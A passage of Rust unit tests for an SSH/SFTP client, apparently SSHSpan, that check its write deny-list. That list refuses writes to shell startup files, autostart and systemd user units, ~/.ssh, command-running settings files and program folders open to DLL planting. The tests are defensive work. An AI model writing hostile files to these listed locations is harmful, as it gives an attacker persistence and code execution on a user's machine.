            PathBuf::from(r"C:\Users\u\Desktop"),
            PathBuf::from(r"C:\Users\u\Documents"),
        ];
        for dir in &personal {
            let exe = dir.join("SSHSpan.exe");
            let program = app_program_locations(Some(&exe), None, Some(home), &personal, true);
            assert_eq!(program.files, vec![exe.clone()], "{}", dir.display());
            assert_eq!(program.dll_dirs, vec![dir.clone()]);
        }
        let installed = PathBuf::from(r"C:\Program Files\SSHSpan\SSHSpan.exe");
        let program = app_program_locations(Some(&installed), None, Some(home), &personal, true);
        assert_eq!(
            program.files,
            vec![PathBuf::from(r"C:\Program Files\SSHSpan")]
        );
        assert!(program.dll_dirs.is_empty());
        let portable = PathBuf::from(r"C:\Users\u\Downloads\SSHSpan\SSHSpan.exe");
        let program = app_program_locations(Some(&portable), None, Some(home), &personal, true);
        assert_eq!(
            program.files,
            vec![PathBuf::from(r"C:\Users\u\Downloads\SSHSpan")]
        );
    }

    /// Through the deny-list: an ordinary download next to a portable copy in
    /// Downloads is fine; the executable and a DLL right beside it are not.
    #[test]
    fn rw_fix1_downloads_next_to_a_portable_copy_are_refused_only_for_its_files() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        let downloads = base.join("home/Downloads");
        for fine in [
            downloads.join("report.pdf"),
            downloads.join("sub/version.dll"),
        ] {
            assert!(
                s.refusal(&fine, LocalAccess::Write).is_none(),
                "{} stays writable",
                fine.display()
            );
        }
        for p in [
            downloads.join("sshspan.exe"),
            downloads.join("version.dll"),
            downloads.join("VERSION.DLL"),
        ] {
            assert_eq!(
                s.refusal(&p, LocalAccess::Write),
                Some(APP_FILES_REFUSAL),
                "{}",
                p.display()
            );
        }
    }

    /// A path picked in the native save dialog skipped the deny-list - and
    /// the renderer fills in the dialog's suggested name, so one click on
    /// Save could plant a DLL in the install folder. SSHSpan's program is
    /// refused even then. A pick now gets the whole write deny-list
    /// (`fw_s2_a_dialog_picked_download_gets_the_whole_deny_list`), so a file
    /// in SSHSpan's data folders is refused too; it used to be accepted when
    /// picked.
    #[test]
    fn rw_fix1_a_dialog_picked_download_never_writes_the_program_files() {
        // A download target must be absolute, or it is refused for that before
        // the rule under test is reached - and `/fixture` has no drive letter,
        // so on Windows it is not.
        let base = PathBuf::from(if cfg!(windows) {
            r"C:\fixture"
        } else {
            "/fixture"
        });
        let s = sensitive_fixture(&base);
        for p in [
            base.join("opt/SSHSpan/version.dll"),
            base.join("home/Apps/SSHSpan.AppImage"),
            base.join("home/Downloads/version.dll"),
            base.join("local")
                .join(BUNDLE_IDENTIFIER)
                .join("picked-by-hand.txt"),
        ] {
            let err = check_download_target(&p.display().to_string(), true, &s)
                .expect_err("SSHSpan's program and data are never a download target");
            assert_eq!(err.0, APP_FILES_REFUSAL, "{}", p.display());
        }
        assert!(
            check_download_target(
                &base.join("home/Downloads/report.pdf").display().to_string(),
                true,
                &s
            )
            .is_ok(),
            "an ordinary file picked by a human"
        );
    }

    /// GTK opened a save dialog with no folder set in the working directory,
    /// usually home, so a suggested `.bashrc` (a hostile server's file name,
    /// or a compromised renderer's) was one Save and one "Replace?" away
    /// from the user's `~/.bashrc`. A dialog-picked download is refused for
    /// the startup and shell startup locations the typed-path check refuses,
    /// by the same rules; an ordinary file in home or Downloads (a `.bashrc`
    /// in Downloads among them) is still accepted.
    #[cfg(unix)]
    #[test]
    fn fw_r3_a_dialog_picked_download_never_replaces_a_startup_file() {
        let base = std::path::PathBuf::from("/fixture");
        let home = base.join("home");
        let (startup_dirs, shell_startup) = home_startup_locations(
            &home,
            &[home.join(".config")],
            &[join_parts(&home, ".local/share")],
        );
        let s = Locations {
            startup_dirs,
            shell_startup,
            ..fixture_locations(&base)
        }
        .resolve();
        for (p, why) in [
            (home.join(".bashrc"), SHELL_STARTUP_REFUSAL),
            (home.join(".profile"), SHELL_STARTUP_REFUSAL),
            (
                join_parts(&home, ".config/fish/config.fish"),
                SHELL_STARTUP_REFUSAL,
            ),
            (
                join_parts(&home, ".config/autostart/x.desktop"),
                STARTUP_DIRS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/systemd/user/x.service"),
                STARTUP_DIRS_REFUSAL,
            ),
        ] {
            let p = p.display().to_string();
            for granted in [true, false] {
                let err = check_download_target(&p, granted, &s)
                    .expect_err("a startup file is never a download target");
                assert_eq!(err.0, why, "{p} (picked in the dialog: {granted})");
            }
        }
        for p in [
            home.join("notes.txt"),
            home.join(".bashrc.bak"),
            join_parts(&home, "Downloads/report.pdf"),
            join_parts(&home, "Downloads/.bashrc"),
        ] {
            assert!(
                check_download_target(&p.display().to_string(), true, &s).is_ok(),
                "{} was picked by a human",
                p.display()
            );
        }
    }

    /// The public-key and audit-log exports write text the renderer supplies
    /// to a path picked in the save dialog - whose name the renderer
    /// suggested - and accepted `~/.bashrc` there. A text export follows the
    /// rule of a dialog-picked download, the whole write deny-list: never a
    /// shell startup file, a startup folder (reached through a linked folder
    /// too), `~/.ssh`, settings that run commands, the folder settings or
    /// SSHSpan's own program files - in the words of an export, and nothing
    /// is written. An ordinary file in home or Downloads is written as
    /// before.
    #[cfg(unix)]
    #[test]
    fn fw_r12_a_dialog_picked_text_export_gets_the_write_deny_list() {
        let local = LocalDir::new();
        let base = local.0.clone();
        let home = base.join("home");
        std::fs::create_dir_all(join_parts(&home, ".config/autostart")).unwrap();
        std::fs::create_dir_all(home.join("Downloads")).unwrap();
        // A folder that leads into ~/.config by a link.
        std::os::unix::fs::symlink(home.join(".config"), home.join("settings")).unwrap();
        let config = [home.join(".config")];
        let (startup_dirs, shell_startup) =
            home_startup_locations(&home, &config, &[join_parts(&home, ".local/share")]);
        let s = Locations {
            startup_dirs,
            shell_startup,
            program_files: home_program_locations(&home, &config, &[]),
            ..fixture_locations(&base)
        }
        .resolve();
        let export = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA exported-by-sshspan";
        for (p, why) in [
            (home.join(".bashrc"), EXPORT_SHELL_STARTUP_REFUSAL),
            (home.join(".profile"), EXPORT_SHELL_STARTUP_REFUSAL),
            (
                join_parts(&home, ".config/autostart/key.desktop"),
                EXPORT_STARTUP_DIRS_REFUSAL,
            ),
            (
                join_parts(&home, "settings/autostart/key.desktop"),
                EXPORT_STARTUP_DIRS_REFUSAL,
            ),
            (
                join_parts(&base, "opt/SSHSpan/key.pub"),
                EXPORT_APP_FILES_REFUSAL,
            ),
            (join_parts(&home, ".ssh/config"), EXPORT_SSH_DIR_REFUSAL),
            (home.join(".gitconfig"), EXPORT_PROGRAM_SETTINGS_REFUSAL),
            (home.join(".vimrc"), EXPORT_PROGRAM_SETTINGS_REFUSAL),
            (home.join(".exrc"), EXPORT_PROGRAM_SETTINGS_REFUSAL),
            (home.join(".emacs"), EXPORT_PROGRAM_SETTINGS_REFUSAL),
            (
                home.join(".pam_environment"),
                EXPORT_PROGRAM_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/git/config"),
                EXPORT_PROGRAM_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/user-dirs.dirs"),
                EXPORT_FOLDER_SETTINGS_REFUSAL,
            ),
        ] {
            let target = p.display().to_string();
            let err = crate::commands::write_text_export(&target, export, &s)
                .expect_err("never a place on the write deny-list");
            assert_eq!(err.0, why, "{target}");
            assert!(!p.exists(), "{target} was written");
        }
        for p in [
            home.join("id_ed25519.pub"),
            join_parts(&home, "Downloads/audit-log.csv"),
            join_parts(&home, "Downloads/.bashrc"),
        ] {
            let target = p.display().to_string();
            let out = crate::commands::write_text_export(&target, export, &s)
                .unwrap_or_else(|e| panic!("{target}: {}", e.0));
            assert_eq!(out, serde_json::json!({ "ok": true }));
            assert_eq!(std::fs::read_to_string(&p).unwrap(), export, "{target}");
        }
        // The command writes only through that function.
        let source = include_str!("mod.rs");
        let start = source.find("pub async fn system_write_text_file(").unwrap();
        let rest = &source[start..];
        let command = &rest[..rest.find("\n}\n").unwrap()];
        assert!(command.contains("write_text_export("), "{command}");
        assert!(!command.contains("write_secret_file("), "{command}");
    }

    /// A private-key export suggests the key's own name - and `.bashrc` is a
    /// valid key name - and a vault backup goes wherever the dialog says;
    /// both were checked only against SSHSpan's data and the system folders.
    /// They get the write deny-list now, in the words of an export - all of it
    /// but ~/.ssh: exporting a private key to ~/.ssh/id_... is ordinary.
    /// Nothing is written where they are refused.
    #[cfg(unix)]
    #[test]
    fn fw_t3_key_and_backup_exports_get_the_deny_list_but_not_for_ssh() {
        let local = LocalDir::new();
        let base = local.0.clone();
        let home = base.join("home");
        std::fs::create_dir_all(home.join(".ssh")).unwrap();
        std::fs::create_dir_all(home.join("Downloads")).unwrap();
        let config = [home.join(".config")];
        let (startup_dirs, shell_startup) =
            home_startup_locations(&home, &config, &[join_parts(&home, ".local/share")]);
        let s = Locations {
            startup_dirs,
            shell_startup,
            program_files: home_program_locations(&home, &config, &[]),
            folder_settings: folder_settings_locations(&config),
            ..fixture_locations(&base)
        }
        .resolve();
        let key =
            b"-----BEGIN OPENSSH PRIVATE KEY-----\nfw-t3\n-----END OPENSSH PRIVATE KEY-----\n";
        for (p, why) in [
            (home.join(".bashrc"), EXPORT_SHELL_STARTUP_REFUSAL),
            (home.join(".gitconfig"), EXPORT_PROGRAM_SETTINGS_REFUSAL),
            (
                join_parts(&home, ".local/bin/id_test"),
                EXPORT_PROGRAM_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/autostart/id_test"),
                EXPORT_STARTUP_DIRS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/user-dirs.dirs"),
                EXPORT_FOLDER_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&base, "opt/SSHSpan/id_test"),
                EXPORT_APP_FILES_REFUSAL,
            ),
        ] {
            let target = p.display().to_string();
            let err = crate::commands::write_key_export(&target, key, &s)
                .expect_err("never a place on the deny-list but ~/.ssh");
            assert_eq!(err.0, why, "{target}");
            assert!(!p.exists(), "{target} was written");
        }
        for p in [
            home.join(".ssh/id_test"),
            join_parts(&home, "Downloads/id_test"),
        ] {
            let target = p.display().to_string();
            crate::commands::write_key_export(&target, key, &s)
                .unwrap_or_else(|e| panic!("{target}: {}", e.0));
            assert_eq!(std::fs::read(&p).unwrap(), key, "{target}");
        }
        // The vault backup: the same rule.
        let db = crate::db::Database::open_at(base.join("fw-t3.db")).unwrap();
        let backup_to = |p: &std::path::Path| {
            crate::commands::export_backup_to_path_with(
                &db,
                "fw-t3-master",
                &p.display().to_string(),
                &s,
                &|| Ok(()),
            )
        };
        let profile = home.join(".profile");
        let err = backup_to(&profile).expect_err("never a shell startup file");
        assert_eq!(err.0, EXPORT_SHELL_STARTUP_REFUSAL);
        assert!(!profile.exists(), "nothing written");
        let backup = join_parts(&home, "Downloads/vault-backup.json");
        backup_to(&backup).unwrap_or_else(|e| panic!("{}", e.0));
        assert!(backup.exists());
        // The commands write only through those.
        let source = include_str!("mod.rs");
        let body = |signature: &str| {
            let start = source.find(signature).unwrap();
            let rest = &source[start..];
            &rest[..rest.find("\n}\n").unwrap()]
        };
        let key_export = body("pub async fn key_export_to_file(");
        assert!(key_export.contains("write_key_export("), "{key_export}");
        assert!(!key_export.contains("write_secret_file("), "{key_export}");
        assert!(body("fn export_backup_to_path(").contains("export_backup_to_path_with("));
    }

    /// A private-key export or a vault backup that SSHSpan wrote is no upload
    /// source, wherever it was saved and whatever it is named (a `.pub`
    /// name does not make it a public key), also after a rename; an ordinary
    /// neighbour is still uploadable. The audit rows do not say where.
    #[test]
    fn sec_own_secret_exports_are_refused_as_upload_sources() {
        let dir = std::env::temp_dir().join(format!("sshspan-own-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let db = crate::db::Database::open_at(dir.join("t.db")).unwrap();
        let readable = |p: &std::path::Path| {
            validate_sftp_local_path(&p.display().to_string(), LocalAccess::Read).map_err(|e| e.0)
        };
        let other = dir.join("notes.txt");
        std::fs::write(&other, b"hello").unwrap();
        assert_eq!(readable(&other), Ok(()));

        // A vault backup, through the command's own path.
        let backup = dir.join("vault-backup.json");
        assert_eq!(readable(&backup), Ok(()), "nothing is there yet");
        super::super::export_backup_to_path(&db, "pw", &backup.display().to_string(), &|| Ok(()))
            .unwrap();
        assert_eq!(readable(&backup), Err(OWN_EXPORT_READ_REFUSAL.to_string()));
        let audit = db.list_audit(10).unwrap();
        assert!(
            audit.iter().all(|a| !a.details.contains("vault-backup")),
            "the audit row names no location: {audit:?}"
        );

        // A private-key export named like a public key.
        let key = dir.join("id_ed25519.pub");
        std::fs::write(&key, b"-----BEGIN OPENSSH PRIVATE KEY-----\n").unwrap();
        record_own_secret_export(&db, &key);
        assert_eq!(readable(&key), Err(OWN_EXPORT_READ_REFUSAL.to_string()));
        // Kept for the next start.
        let kept = db.get_config(OWN_SECRET_EXPORTS_KEY).unwrap().unwrap();
        assert!(kept.contains("id_ed25519.pub"), "{kept}");
        #[cfg(unix)]
        {
            let renamed = dir.join("innocent.txt");
            std::fs::rename(&key, &renamed).unwrap();
            assert_eq!(
                readable(&renamed),
                Err(OWN_EXPORT_READ_REFUSAL.to_string()),
                "the same file under another name"
            );
        }
        assert_eq!(readable(&other), Ok(()), "other files are unaffected");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A deleted export leaves its inode number behind, and the filesystem
    /// may hand that number to the next file created. An unrelated file that
    /// shares only the (device, inode) of a remembered export is not the
    /// export; the same file under another name still is.
    #[cfg(unix)]
    #[test]
    fn sec_a_reused_inode_does_not_make_an_unrelated_file_an_own_export() {
        let dir = std::env::temp_dir().join(format!("sshspan-ino-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("unrelated.txt");
        std::fs::write(&file, b"an ordinary file").unwrap();
        let (dev, ino, len, sec, nsec) = file_identity(&file).unwrap();

        // What a deleted export would have left: same device and inode, but a
        // different length (and time).
        let stale = dir.join("deleted-export.json");
        let mut list = OWN_SECRET_EXPORTS.lock().unwrap();
        list.push(OwnSecretExport {
            path: stale.clone(),
            identity: Some((dev, ino, len + 7, sec - 3, nsec)),
        });
        drop(list);
        assert!(
            !is_own_secret_export(&file),
            "a shared inode number alone is not the export"
        );

        // The real thing: the same file (same bytes and time) is the export,
        // whatever it is now called.
        let mut list = OWN_SECRET_EXPORTS.lock().unwrap();
        list.retain(|e| e.path != stale);
        list.push(OwnSecretExport {
            path: stale.clone(),
            identity: Some((dev, ino, len, sec, nsec)),
        });
        drop(list);
        assert!(is_own_secret_export(&file), "the export under another name");

        OWN_SECRET_EXPORTS
            .lock()
            .unwrap()
            .retain(|e| e.path != stale);
        std::fs::remove_dir_all(&dir).ok();
    }

    // ── SFTP errors say what failed, once ───────────────────────────────

    /// A bare SFTP failure read "mkdir failed: Failure: Failure" (the status
    /// name twice and nothing else); every remote list, mkdir, remove and
    /// rename error now goes through `sftp_error_detail`, which names the
    /// status and its code once.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_b5_remote_errors_name_the_status_once() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/a", b"a");
        fx.write("/full/kept", b"k");
        fx.knobs.lock().unwrap().remove_refused = vec!["/full/kept".into()];
        let errors = [
            (
                "mkdir",
                remote_mkdir(&sftp, "/missing/new").await.unwrap_err().0,
            ),
            (
                "rename",
                remote_rename(&sftp, "/a", "/missing/b")
                    .await
                    .unwrap_err()
                    .0,
            ),
            (
                "remove",
                remote_remove(&sftp, "/missing", false).await.unwrap_err().0,
            ),
            (
                "remove a folder",
                remote_remove(&sftp, "/full", true).await.unwrap_err().0,
            ),
            (
                "list",
                list_entries(&sftp, "/missing").await.err().unwrap().0,
            ),
        ];
        for (what, message) in errors {
            assert!(message.contains("(code "), "{what}: {message}");
            for name in ["Failure", "No such file", "Permission denied"] {
                assert!(
                    !message.contains(&format!("{name}: {name}")),
                    "{what}: {message}"
                );
            }
        }
    }

    // ── A rename, a move or a new file replaces nothing ────────────────

    /// A server whose RENAME replaces, with everything that can be at a name: a file, an
    /// empty folder, a link that leads nowhere and one that leads to a file.
    #[cfg(unix)]
    async fn taken_names() -> (
        crate::sftp::session::SftpSession,
        crate::sftp::testkit::Fixture,
        [&'static str; 4],
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.knobs.lock().unwrap().rename_refuses_existing = false;
        fx.write("/a", b"a");
        fx.write("/d/file", b"kept");
        fx.mkdir("/d/folder");
        fx.symlink("nowhere", "/d/dangling");
        fx.symlink("file", "/d/link");
        (sftp, fx, ["/d/file", "/d/folder", "/d/dangling", "/d/link"])
    }

    /// What is at each of the names, and that nothing else came.
    #[cfg(unix)]
    fn taken_names_are_untouched(fx: &crate::sftp::testkit::Fixture) {
        assert_eq!(fx.read("/d/file"), b"kept");
        assert!(fx.path("/d/folder").is_dir());
        let leads_to = |link| std::fs::read_link(fx.path(link)).unwrap();
        assert_eq!(leads_to("/d/dangling"), std::path::Path::new("nowhere"));
        assert_eq!(leads_to("/d/link"), std::path::Path::new("file"));
        assert_eq!(std::fs::read_dir(fx.path("/d")).unwrap().count(), 4);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_remote_rename_replaces_nothing_on_a_server_whose_rename_does() {
        let (sftp, fx, taken) = taken_names().await;
        fx.mkdir("/folder");
        for from in ["/a", "/folder"] {
            for to in taken {
                let refused = remote_rename(&sftp, from, to).await;
                let name = to.rsplit('/').next().unwrap();
                assert_eq!(
                    refused.unwrap_err().0,
                    format!("{name} already exists."),
                    "{from} to {to}"
                );
                assert!(fx.exists(from), "{from} to {to}");
                taken_names_are_untouched(&fx);
            }
        }
        // Not checked is not free.
        fx.knobs.lock().unwrap().lstat_refused = vec!["/d/file".into()];
        let refused = remote_rename(&sftp, "/a", "/d/file").await.unwrap_err().0;
        assert!(refused.contains("could not be checked"), "{refused}");
        assert_eq!(
            (fx.read("/a"), fx.read("/d/file")),
            (b"a".into(), b"kept".into())
        );
        assert!(!fx.ops().iter().any(|op| op.contains("rename")));

        remote_rename(&sftp, "/a", "/d/free").await.unwrap();
        assert_eq!(fx.read("/d/free"), b"a");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_new_remote_file_replaces_nothing() {
        let (sftp, fx, taken) = taken_names().await;
        for path in taken {
            let refused = remote_touch(&sftp, path).await.unwrap_err().0;
            let name = path.rsplit('/').next().unwrap();
            assert_eq!(refused, format!("{name} already exists."));
            taken_names_are_untouched(&fx);
        }
        // The server does not say what is there: that file was emptied.
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.lstat_refused = vec!["/d/file".into()];
            knobs.stat_refused = vec!["/d/file".into()];
        }
        let refused = remote_touch(&sftp, "/d/file").await.unwrap_err().0;
        assert!(refused.contains("could not be checked"), "{refused}");
        taken_names_are_untouched(&fx);

        // It comes between the check and the OPEN.
        fx.knobs.lock().unwrap().swap_for_link_on_open = Some(("/late".into(), "a".into()));
        assert!(remote_touch(&sftp, "/late").await.is_err());
        assert_eq!(fx.read("/a"), b"a");

        remote_touch(&sftp, "/d/free").await.unwrap();
        assert_eq!(fx.read("/d/free"), b"");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_new_remote_folder_says_that_its_name_is_taken() {
        let (sftp, fx, taken) = taken_names().await;
        for path in taken {
            let refused = remote_mkdir(&sftp, path).await.unwrap_err().0;
            let name = path.rsplit('/').next().unwrap();
            assert_eq!(refused, format!("{name} already exists."));
        }
        taken_names_are_untouched(&fx);
        remote_mkdir(&sftp, "/d/free").await.unwrap();
        assert!(fx.path("/d/free").is_dir());
    }

    #[cfg(unix)]
    #[test]
    fn a_local_rename_replaces_nothing() {
        let local = LocalDir::new();
        let base = canonical(&local);
        let sensitive = sensitive_fixture(&base);
        let at = |name: &str| base.join(name).display().to_string();
        std::fs::write(at("a"), "a").unwrap();
        std::fs::write(at("file"), "kept").unwrap();
        std::fs::create_dir(at("folder")).unwrap();
        std::os::unix::fs::symlink("nowhere", at("dangling")).unwrap();
        for to in ["file", "folder", "dangling"] {
            let refused = local_rename_with(&at("a"), &at(to), false, &sensitive, &|| {});
            assert_eq!(refused.unwrap_err().0, format!("{to} already exists."));
        }
        // A name with a path in it would move the file.
        let refused = local_rename_with(&at("a"), &at("folder/a"), false, &sensitive, &|| {});
        assert_eq!(
            refused.unwrap_err().0,
            "A new name cannot have a path in it."
        );
        // In a file there is no name to check.
        let refused = local_name_is_free(&base.join("file/x")).unwrap_err().0;
        assert!(refused.contains("could not be checked"), "{refused}");
        assert_eq!(std::fs::read_to_string(at("a")).unwrap(), "a");
        assert_eq!(std::fs::read_to_string(at("file")).unwrap(), "kept");
        assert!(std::fs::read_link(at("dangling")).is_ok());

        // A link that leads nowhere has a name like any other.
        local_rename_with(&at("dangling"), &at("free"), false, &sensitive, &|| {}).unwrap();
        assert!(std::fs::read_link(at("free")).is_ok());
    }

    /// A move keeps every rule of a rename, for both of its ends.
    #[cfg(unix)]
    #[test]
    fn a_local_move_keeps_the_name_and_replaces_nothing() {
        let local = LocalDir::new();
        let base = canonical(&local);
        for dir in ["home/.ssh", "home/docs/folder", "folder/sub", "taken/a"] {
            std::fs::create_dir_all(base.join(dir)).unwrap();
        }
        let sensitive = sensitive_fixture(&base);
        let at = |name: &str| base.join(name).display().to_string();
        let mv = |from: &str, to: &str| {
            local_rename_with(&at(from), &at(to), true, &sensitive, &|| {}).map_err(|e| e.0)
        };
        std::fs::write(at("a"), "a").unwrap();
        std::fs::write(at("home/docs/a"), "kept").unwrap();
        std::fs::write(at("home/.ssh/key"), "key").unwrap();
        std::os::unix::fs::symlink(base.join("home/.ssh"), at("way-in")).unwrap();
        std::os::unix::fs::symlink(base.join("folder/sub"), at("way-back")).unwrap();
        std::os::unix::fs::symlink("nowhere", at("dangling")).unwrap();
        assert_eq!(mv("a", "home/docs/a").unwrap_err(), "a already exists.");
        assert_eq!(mv("a", "taken/a").unwrap_err(), "a already exists.");
        assert_eq!(
            mv("folder", "home/docs/folder").unwrap_err(),
            "folder already exists.",
            "an empty folder is not replaced either"
        );
        assert_eq!(
            mv("a", "folder/b").unwrap_err(),
            "A move does not change the name."
        );
        for dir in ["home/.ssh", "way-in"] {
            assert!(mv("a", &format!("{dir}/a")).is_err(), "into {dir}");
            assert!(mv(&format!("{dir}/key"), "folder/key").is_err(), "{dir}");
        }
        assert!(
            mv("home", "folder/home").is_err(),
            "it holds a protected folder"
        );
        for to in ["folder/folder", "folder/sub/folder", "way-back/folder"] {
            assert!(mv("folder", to).is_err(), "{to} is in the folder itself");
        }
        assert!(base.join("folder/sub").is_dir());
        assert_eq!(std::fs::read_to_string(at("a")).unwrap(), "a");
        assert_eq!(std::fs::read_to_string(at("home/docs/a")).unwrap(), "kept");

        mv("a", "folder/a").unwrap();
        assert_eq!(std::fs::read_to_string(at("folder/a")).unwrap(), "a");
        assert!(!base.join("a").exists());
        // The link itself, not what it leads to.
        mv("dangling", "folder/dangling").unwrap();
        assert!(std::fs::read_link(at("folder/dangling")).is_ok());
        // Between two disks: no error of the system, and nothing half done.
        let other_disk = std::io::Error::from(std::io::ErrorKind::CrossesDevices);
        assert_eq!(
            local_rename_failed(std::path::Path::new("/x/a.txt"), &other_disk),
            "a.txt was not moved: that folder is on another disk. Use the file manager."
        );
    }

    // ── A remote file of unknown size is hashed to its end ─────────────

    #[cfg(unix)]
    fn sha256_hex(bytes: &[u8]) -> String {
        use sha2::{Digest, Sha256};
        format!("{:x}", Sha256::digest(bytes))
    }

    /// A server that reports no size used to be hashed as an EMPTY file, so
    /// with transfer verification on every copy from or to it was a
    /// "checksum mismatch" - and the fresh copy was deleted.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_b6_a_file_of_unknown_size_is_hashed_to_its_end() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        let payload: Vec<u8> = (0..600_000u32).map(|i| (i % 251) as u8).collect();
        fx.write("/big.bin", &payload);
        fx.knobs.lock().unwrap().strip_size_mtime = true;
        assert_eq!(
            remote_sha256(&sftp, "/big.bin", None).await.unwrap(),
            sha256_hex(&payload)
        );
        // A server that fails the read at the end (instead of answering
        // end-of-file) yields an error - never the digest of a part, which
        // would read as a mismatch.
        fx.knobs.lock().unwrap().read_fail_at = Some(payload.len() as u64);
        assert!(remote_sha256(&sftp, "/big.bin", None).await.is_err());
        // With the size known the reads stop at it, as before: the failing
        // end is never reached.
        fx.knobs.lock().unwrap().strip_size_mtime = false;
        assert_eq!(
            remote_sha256(&sftp, "/big.bin", None).await.unwrap(),
            sha256_hex(&payload)
        );
    }
}
